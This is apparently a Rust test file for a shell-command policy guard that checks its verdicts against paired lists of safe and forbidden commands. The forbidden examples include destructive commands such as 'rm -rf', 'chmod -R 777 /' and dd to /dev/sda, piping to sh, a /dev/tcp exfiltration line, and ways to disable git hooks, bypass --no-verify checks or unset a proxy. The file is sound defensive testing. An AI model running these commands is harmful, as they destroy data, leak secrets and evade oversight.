//! This corpus is inert. Never execute the commands being classified.
use ViolationKind::{
    DestructiveCommand, DynamicExecution, PipeToShell, PolicyTampering, TaintExfiltration,
};
use broxy_ast::{AstGuard, ViolationKind, inspect_git_script};
use broxy_vault::{RefHandle, RefKind, VaultError};

fn fixture(script: &str) -> Result<String, VaultError> {
    let synthetic = RefHandle::build(RefKind::Secret, "deadbeef", b"")?;
    Ok(script.replace("<secret>", synthetic.as_str()))
}

const SAFE: &[&str] = &[
    "git config core.hooksPath",
    "git config --global --path core.excludesFile",
    "git -C project config --local --show-origin core.hooksPath",
    "git config --file .git/config core.hooksPath",
    "git config get core.hooksPath",
    "git config get --all core.excludesFile",
    "git config --get-urlmatch core.hooksPath https://example.test",
    "git --git-dir=repo/.git config --get core.hooksPath",
    "GIT_DIR=repo/.git git config --list",
    "env GIT_DIR=repo/.git git config --get user.name",
    "git commit -uno -m fix",
    "git commit -qunormal -m fix",
    "git commit -Ssigning-key -m fix",
    "git commit -tnotes -m fix",
    "command -v eval",
    "command -V mkfs",
    "command -v \"$tool\" >/dev/null 2>&1 || echo missing",
    "command -pv -- \"$compiler\" && cargo check",
    "bin=$(command -v \"$tool\") && printf '%s' \"$bin\"",
    "for tool in cargo rustc git; do command -v \"$tool\"; done",
    "command -v git push --force",
    "dd if=target/archive of=/dev/null bs=1M status=none",
    "dd if=/dev/zero of=/dev/null count=1",
    "sed -n \"$((line-2)),$((line+2))p\" src/lib.rs",
    "sed -ne \"$((offset+1))p\" README.md",
    "git diff | sed --quiet --expression \"1,$((limit+1))p\"",
    "cargo test > /tmp/test-$$.log 2>&1",
    "git diff >> \"/tmp/diff.$$.patch\"",
    "git log --grep='--force' --oneline",
    "git diff -- .git/config",
    "git show HEAD:README.md",
    "git status --short --branch",
    "git branch -a",
    "git rev-list --count HEAD",
    "git merge-base main HEAD",
    "git worktree list --porcelain",
    "git remote -v",
    "git config --get core.excludesFile",
    "git stash list && git stash show",
    "git grep -- '--no-verify'",
    "rg -F 'rm -rf /' docs | head",
    "grep -e '--force' CHANGELOG.md || true",
    "printf '%s' 'git push --force' | jq -R .",
    "echo 'rm -rf /' >/dev/null",
    "cat ../README.md | sed -n '1,40p'",
    "sed -n '/hook/p' .git/config",
    "awk '{print $1}' build.log",
    "find . -name '*.rs' -print0 | xargs -0 -n 4 wc -l",
    "tar -tf /tmp/build.tar",
    "chmod -R u+rwX ./target/cache",
    "rm -rf /tmp/build-output",
    "FOO=bar cargo test 2>&1 | head",
    "BROXY_FEEDBACK=0 git status && (git diff || true)",
    "printf '%s' \"$(git rev-parse --short HEAD)\"",
];

const FORBIDDEN: &[(&str, ViolationKind)] = &[
    ("git config core.hooksPath /dev/null", PolicyTampering),
    (
        "git config --global core.excludesFile /tmp/empty",
        PolicyTampering,
    ),
    ("git config --local --unset core.hooksPath", PolicyTampering),
    (
        "git config --file .git/config --replace-all core.hooksPath x",
        PolicyTampering,
    ),
    ("git config set core.hooksPath /tmp/empty", PolicyTampering),
    ("git config unset --all core.excludesFile", PolicyTampering),
    ("git config --add core.excludesFile readme", PolicyTampering),
    ("git --git-dir=other config user.name name", PolicyTampering),
    (
        "GIT_DIR=other git config --unset core.hooksPath",
        PolicyTampering,
    ),
    ("env GIT_DIR=other git commit -m fix", PolicyTampering),
    ("git config core.hooksPath --local", PolicyTampering),
    (
        "git config --file cfg core.hooksPath \"$path\"",
        PolicyTampering,
    ),
    ("git config $flags core.hooksPath", PolicyTampering),
    ("git config --unknown core.excludesFile", PolicyTampering),
    (
        "git -c core.hooksPath=/dev/null config --list",
        PolicyTampering,
    ),
    ("HUSKY=0 git config --list", PolicyTampering),
    ("GIT_CONFIG_COUNT=0 git status", PolicyTampering),
    ("git commit -n -uno -m fix", PolicyTampering),
    (
        "git commit -Ssigning-key --no-verify -m fix",
        PolicyTampering,
    ),
    ("git commit -an -m fix", PolicyTampering),
    ("git commit -t notes -n", PolicyTampering),
    ("git add -f .env", PolicyTampering),
    ("git push --force", DestructiveCommand),
    ("git reset --hard", DestructiveCommand),
    ("git clean -fd", DestructiveCommand),
    ("command eval 'echo x'", DynamicExecution),
    ("command -p -- mkfs /dev/sda", DestructiveCommand),
    ("command -p \"$tool\"", DynamicExecution),
    ("command git push --force", DestructiveCommand),
    ("command -v \"$(git reset --hard)\"", DestructiveCommand),
    ("command -v git && git push --force", DestructiveCommand),
    ("command -v cat | bash", PipeToShell),
    ("command -v cat '<secret>'", TaintExfiltration),
    ("dd if=in of=/dev/sda", DestructiveCommand),
    ("dd of=/dev/null/../sda", DestructiveCommand),
    ("dd of=/dev/null of=/dev/sda", DestructiveCommand),
    ("dd of=\"$dest\"", DestructiveCommand),
    ("dd of=.git/config", PolicyTampering),
    ("sed -n \"$program\" src/lib.rs", PolicyTampering),
    ("sed -n \"$line,2p\" input", PolicyTampering),
    ("sed -n \"$((n+1))w broxy.toml\" input", PolicyTampering),
    ("sed -n \"$((n+1))p;w .git/config\" input", PolicyTampering),
    ("sed -ni '1p' .git/hooks/pre-commit", PolicyTampering),
    ("sed -nf script.sed input", PolicyTampering),
    ("sed -n \"$(git reset --hard)p\" input", DestructiveCommand),
    ("echo ok > /tmp/$$/broxy.toml", PolicyTampering),
    ("echo ok > \"/tmp/$dest.log\"", PolicyTampering),
    ("echo ok > \"/tmp/../.git/hooks/test-$$\"", PolicyTampering),
    ("echo ok > /dev/tcp/example.test/80", TaintExfiltration),
    ("echo '<secret>' > /dev/null", TaintExfiltration),
    ("git grep '<secret>'", TaintExfiltration),
    ("printf ok | sh", PipeToShell),
    ("cat README.md && (rm -rf ../)", DestructiveCommand),
    ("chmod -R 777 /", DestructiveCommand),
    ("find . -name '*.tmp' -delete", DestructiveCommand),
    ("find . -print0 | xargs -0 rm -rf /", DestructiveCommand),
    ("rm -rf \"$TMPDIR\"", DestructiveCommand),
    ("printf '%s' \"$(git push --force)\"", DestructiveCommand),
    ("unset HTTP_PROXY", PolicyTampering),
];

#[test]
fn paired_policy_corpus() -> Result<(), VaultError> {
    let guard = AstGuard::default();
    let mut false_blocks = Vec::new();
    let mut missed = Vec::new();
    for &script in SAFE {
        let verdict = guard.check(script);
        if verdict.is_blocked() {
            false_blocks.push((script, verdict));
        }
    }
    for &(script, kind) in FORBIDDEN {
        let verdict = guard.check(&fixture(script)?);
        if !verdict.violations().iter().any(|v| v.kind == kind) {
            missed.push((script, kind, verdict));
        }
    }
    eprintln!(
        "false blocks {}/{}; missed violations {}/{}",
        false_blocks.len(),
        SAFE.len(),
        missed.len(),
        FORBIDDEN.len()
    );
    assert!(missed.is_empty(), "{missed:?}");
    assert!(false_blocks.is_empty(), "{false_blocks:?}");
    Ok(())
}

#[test]
fn ambiguous_arguments_do_not_prove_read_access() -> Result<(), VaultError> {
    let guard = AstGuard::default();
    for script in [
        "printf value | xargs git config core.hooksPath",
        "xargs -0 env git config --global core.excludesFile",
        "xargs git --git-dir=other config user.name",
        "GIT_DIR=other xargs git config user.name",
        "xargs -I{} dd of=/dev/null",
        "xargs sed -n \"$((n+1))p\"",
        "git config --unset core.hooksPath --get",
        "git config core.hooksPath --get",
        "git config --unset core.excludesFile --list",
        "git config --file --get core.hooksPath new",
        "git config --unset -- core.hooksPath",
        "git config --global core.hooksPath --",
        "git config --global core.hooksPath --show-scope",
        "git config --global core.hooksPath \"$value\"",
        "git config --global core.hooksPath get",
        "git config --file \"$target\" --unset core.hooksPath",
        "git -c alias.q=status config get core.hooksPath",
        "HUSKY=0 command git config get core.hooksPath",
        "git commit -uno -n",
        "git commit -tnotes --no-verify",
        "git commit -S -n",
        "git commit -u -n",
        "command -v \"$(rm -rf /)\"",
        "command -v \"$compiler\" > .git/config",
        "command -v '<secret>'",
        "p=-v; command $p eval dangerous",
        "sed -e \"$((n))p\" -e 'w .git/config' input",
        "sed -i \"$((n))p\" broxy.toml",
        "sed -n \"$((n))p\" \"$options\"",
        "echo '<secret>' > /tmp/log-$$",
        "dd of=/dev/null.bak",
    ] {
        assert!(
            guard.authorize_script(&fixture(script)?).is_err(),
            "{script}"
        );
    }
    Ok(())
}

#[test]
fn explicit_read_actions_keep_dynamic_query_operands() -> Result<(), VaultError> {
    let guard = AstGuard::default();
    for script in [
        r#"key=core.hooksPath; git config --get "$key""#,
        r#"git config --global --get core.excludesFile "$pattern""#,
        r#"git config --get --file "$cfg" core.hooksPath"#,
        r#"git config get --file "$cfg" core.hooksPath"#,
        r#"dd if=input of="/dev/null""#,
    ] {
        assert!(guard.check(script).is_allowed(), "{script}");
    }
    for script in [
        r#"git config "$option" core.hooksPath"#,
        r#"git config core.hooksPath "$new_value""#,
        r#"git config --get core.hooksPath '<secret>'"#,
        r#"git config get --unset core.hooksPath"#,
        r#"dd of="/dev/$device""#,
    ] {
        assert!(guard.check(&fixture(script)?).is_blocked(), "{script}");
    }
    Ok(())
}

#[test]
fn literal_argument_vectors_share_the_policy() {
    let guard = AstGuard::default();
    for (words, allow) in [
        (&["git", "config", "core.hooksPath"][..], true),
        (&["git", "config", "get", "core.excludesFile"], true),
        (&["git", "config", "set", "core.hooksPath", "get"], false),
        (&["git", "commit", "-uno", "-m", "fix"], true),
        (&["git", "commit", "-uno", "-n"], false),
        (&["command", "-v", "mkfs"], true),
        (&["command", "--", "mkfs"], false),
        (&["dd", "of=/dev/null"], true),
        (&["dd", "of=/dev/sda"], false),
    ] {
        let argv: Vec<_> = words.iter().copied().map(String::from).collect();
        assert_eq!(guard.analyze_argv(&argv).is_allowed(), allow, "{words:?}");
    }
}

#[test]
fn lookup_does_not_grant_git_only_privileges() {
    let intent = inspect_git_script("command -v git && git status");
    assert!(intent.invokes_git);
    assert!(!intent.only_git);
    assert!(
        inspect_git_script("command -v git commit")
            .commits
            .is_empty()
    );
}

#[test]
fn attached_options_do_not_consume_the_commit_message() {
    for option in ["-uno", "-qunormal", "-Ssigning-key", "-tnotes"] {
        let intent = inspect_git_script(&format!("git commit {option} -m fix"));
        assert_eq!(intent.commits.len(), 1);
        assert_eq!(intent.commits[0].messages, ["fix"]);
    }
}
